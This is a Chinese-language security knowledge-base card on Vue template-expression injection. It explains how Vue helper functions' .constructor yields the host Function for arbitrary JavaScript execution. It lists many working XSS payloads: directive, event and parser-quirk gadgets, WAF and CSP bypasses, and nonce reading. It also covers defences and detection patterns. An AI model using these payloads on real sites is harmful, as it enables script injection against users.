---
id: web-generic-xss-vue-template-expression-scope-function-constructor
title: Vue 模板/指令表达式注入：作用域函数 .constructor 取宿主 Function 执行任意 JS（v2 _c/_v/_s，v3 _openBlock/_Vue.h/$emit）
type: scenario
domain: web
path: web/generic/xss
technique: vue-template-expression-scope-helper-constructor-function-xss
tags:
- vue
- xss
- script-gadget
- template-injection
- function-constructor
- csp
- waf-bypass
- javascript
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V977
  verified_at: '2026-11-20T22:16:39+08:00'
  notes: 已对照原文核对；new Function(code)+with(_ctx) 作用域、v2 _c/_v/_s/_b 与 v3 _openBlock/_createBlock/_toDisplayString/_createVNode/_withCtx/_capitalize/_Vue.h/$emit、事件 $event/path/composedPath/this、指令与解析器怪癖缩写向量、CSP nonce 读取均与原文一致；原文未声明 Vue 受影响版本区间故未设 affected_versions；在线 POC 为外链未验证。
url: /docs/web/generic/xss/web-generic-xss-vue-template-expression-scope-function-constructor/
draft: false
kb_aliases:
- VueJS XSS
- Vue 模板注入
- Vue 脚本小工具
- Vue script gadget
- _c.constructor
- _openBlock.constructor
- _Vue.h.constructor
- $emit.constructor
- v-show gadget
- v-on gadget
- v-bind gadget
- Vue 表达式注入
---

## 一句话结论

Vue 2/3 的模板表达式会被编译成 `new Function(code)` 生成的渲染函数，并在 `with(_ctx)` 作用域里执行；作用域内暴露的框架 helper 函数（v2 的 `_c`/`_v`/`_s`/`_b`，v3 的 `_openBlock`/`_createBlock`/`_toDisplayString`/`_createVNode`、`_Vue.h`、`$emit` 等）任意一个的 `.constructor` 都是宿主的 `Function` 构造器，因此 `{{_c.constructor('alert(1)')()}}` 一类表达式可直接在页面执行任意 JavaScript；模板注入若落在标签/属性上下文，`v-show`/`v-on`/`v-bind` 及事件表达式提供大量等价且可缩短的 gadget，用于绕过 WAF、HTML 过滤器和放开 unsafe-eval 的 CSP。

## 原理

- Vue 的模板编译器把模板编译为渲染函数源码（v2 在 `compiler/to-function.js` 中 `return new Function(code)`），生成的代码形如 `with(_ctx){ return ... }`。表达式在 `with` 作用域内求值，因此顶层标识符解析先落到当前渲染上下文对象上。
- 编译后的作用域对象上挂着 Vue 注入的运行时 helper：v2 有 `_c`（createElement）、`_v`（createTextVNode）、`_s`（toString）、`_b`（bindObjectProps）等短名；v3 移除了短名，改为 `_openBlock`、`_createBlock`、`_toDisplayString`、`_createVNode`、`_withCtx`、`_capitalize` 等，此外作用域里还能访问 `_Vue`（Vue 全局引用，其 `h` 函数名极短）与组件实例代理上的 `$emit`/`$nextTick`/`$watch`/`$forceUpdate`。
- 任意函数对象的 `.constructor` 都是 `Function` 构造器；`Function('alert(1)')()` 在全局作用域编译并执行代码。由于 `with` 内没有全局 `alert`，攻击者不是直接调用 `alert`，而是借 helper 的 constructor 取回宿主 Function。`_c.constructor\`alert(1)\`` 使用 tagged template 调用，可与函数调用等价，且少写括号。
- 为什么是「脚本小工具」：框架为了渲染模板主动创建了这些可调用对象并把它们暴露在表达式作用域内，等于给攻击者准备了进入宿主 JS 执行的踏脚石；CSP 若为让 Vue runtime compiler 工作而放开 `unsafe-eval`，`new Function` 路径也不被拦截。
- v3 的一个细节：部分向量中的表达式会被 Vue 转成小写（如 `@[_openBlock.constructor...]` 被当作事件名小写化），此时改用作用域中存在的 `_capitalize.constructor\`alert(1)\`()` 规避。

## 触发条件

- 目标页面使用 Vue（v2 或 v3）的 runtime compiler，且用户可控输入被当作模板/表达式编译执行（服务端把输入拼进模板、前端把输入作为 template 编译、或存在其它模板注入点），而不是作为纯文本插值。
- 页面 CSP 未禁止 `unsafe-eval`（Vue runtime compiler 依赖它；若 CSP 严格禁止，Vue 自身表达式也无法运行）。
- XSS 语境：输入可以落在 HTML 标签/属性位置，从而使用指令与事件类 gadget；若落在纯文本节点，`{{...}}` 形式仍可用。

## 利用步骤

1. 判断 Vue 版本与作用域 helper：v2 用 `_c`/`_b`；v3 用 `_openBlock`/`_createBlock`/`_toDisplayString`/`_createVNode`/`_Vue.h`/`$emit`。
2. 基本表达式向量：
   - `{{toString().constructor.constructor('alert(1)')()}}`
   - `{{_c.constructor('alert(1)')()}}` / `{{_b.constructor\`alert(1)\`()}}`
   - v3：`{{_Vue.h.constructor\`alert(1)\`()}}`、`{{$emit.constructor\`alert(1)\`()}}`
3. 指令上下文向量（任何指令都可做 gadget）：`<p v-show="_c.constructor\`alert(1)\`()">`、`<x v-on:click='_b.constructor\`alert(1)\`()'>`、`<x v-bind:a='_b.constructor\`alert(1)\`()'>`。
4. 解析器怪癖缩短的等价标签形式：`<x @[_b.constructor\`alert(1)\`()]>`、`<x :[_b.constructor\`alert(1)\`()]>`、`<p v-=_c.constructor\`alert(1)\`()>`、`<x #[_c.constructor\`alert(1)\`()]>`、`<p :=_c.constructor\`alert(1)\`()>`。
5. 事件上下文取 window：`<img src @error="e=$event.path;e[e.length-1].alert(1)">`、跨浏览器版 `<img src @error="e=$event.composedPath().pop().alert(1)">`；Vue 生成代码非严格模式，函数内 `this` 即 window：`<img src @error=this.alert(1)>`、`<svg @load=this.alert(1)>`、`<svg@load=this.alert(1)>`。
6. v3 特化：事件用 `_withCtx.constructor\`alert(1)\`()` 或 `<x @click=$event.view.alert(1)>`；被小写化破坏时用 `_capitalize.constructor\`alert(1)\`()`。
7. CSP 场景：若策略放开 unsafe-eval，可用 `{{_c.constructor\`alert(document.currentScript.nonce)\`()}}`（v2）或 `{{_Vue.h.constructor\`alert(document.currentScript.nonce)\`()}}`（v3）读取 nonce，配合后续 nonce 利用。

## PoC

```html
<!-- Vue 2 -->
{{_c.constructor('alert(1)')()}}
<p v-show="_c.constructor`alert(1)`()">
<img src @error=this.alert(1)>

<!-- Vue 3 -->
{{_Vue.h.constructor`alert(1)`()}}
{{$emit.constructor`alert(1)`()}}
<x @click=_withCtx.constructor`alert(1)`()>click</x>
```

说明：若站点同时在用 jQuery，`$('#message').text("{ {_c.constructor('alert(2)')()} }")` 这类被视作安全的文本写入也会形成「沉默的水槽」——文本进入 Vue 控制的 DOM 后被模板编译器再次解析执行。

## 变体与关联

- 同源 gadget：动态组件 `is=script` 可在不写表达式的情况下渲染脚本标签，见 [[web-generic-xss-vue-dynamic-component-is-script-src]]；Vue 3 传送类 gadget 见 [[web-generic-xss-vue-teleport-text-to-script-style]] 与 [[web-generic-xss-vue-reverse-teleport-expression-queryselector]]。
- 框架类比：AngularJS 的表达式/sandbox escape 与本卡同属「框架表达式作用域暴露可调用对象」的脚本小工具思路。
- 沉默的水槽：jQuery `.text()` 等 HTML 编码安全的方法把攻击字符串写进 Vue 模板控制的文本节点后，mustache 语法会被 Vue 编译执行。
- 与 mXSS 组合：属性/标签突变载荷可把反射输入变成真实标签后，再用本卡表达式或 Vue 事件处理器执行，见 [[web-generic-xss-vue-attribute-quote-svg-noscript-mxss]]、[[web-generic-xss-vue-mxss-csp-event-handler-bypass]]。

## 检测与防御

- 不要把用户输入当模板编译；Vue 生产部署使用 runtime-only 构建（无模板编译器），从根上移除 `new Function` 表达式编译面。
- CSP 不要放开 `unsafe-eval`（若 Vue 构建不需要 runtime compiler 则无需放开）；对模板注入点做输出编码，DOMPurify 等 HTML 过滤器不会阻断 mustache 模板语法，需在渲染前按文本处理。
- 检测：请求/存储内容中出现 `_c.constructor`、`_b.constructor`、`_openBlock.constructor`、`_Vue.h.constructor`、`$emit.constructor`、`v-show=`、`v-on:`、`v-bind:` 等模式；WAF 可针对 `.constructor` 后接括号/tagged template 的表达式做规则，但注意绕过变体众多，不能替代框架层修复。
